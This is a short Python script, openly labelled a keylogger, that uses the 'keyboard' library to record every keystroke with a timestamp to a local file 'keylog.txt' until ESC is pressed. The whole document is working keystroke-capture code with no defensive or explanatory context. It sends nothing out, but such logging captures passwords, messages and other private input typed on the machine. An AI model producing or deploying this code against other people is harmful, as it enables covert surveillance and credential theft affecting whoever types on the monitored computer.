import keyboard
import datetime

LOG_FILE = "keylog.txt"

def on_key_press(event):
    with open(LOG_FILE, "a") as f:
        f.write(f"{datetime.datetime.now()} - {event.name}\n")

keyboard.on_press(on_key_press)

print("Keylogger started. Press ESC to stop.")
keyboard.wait('esc')
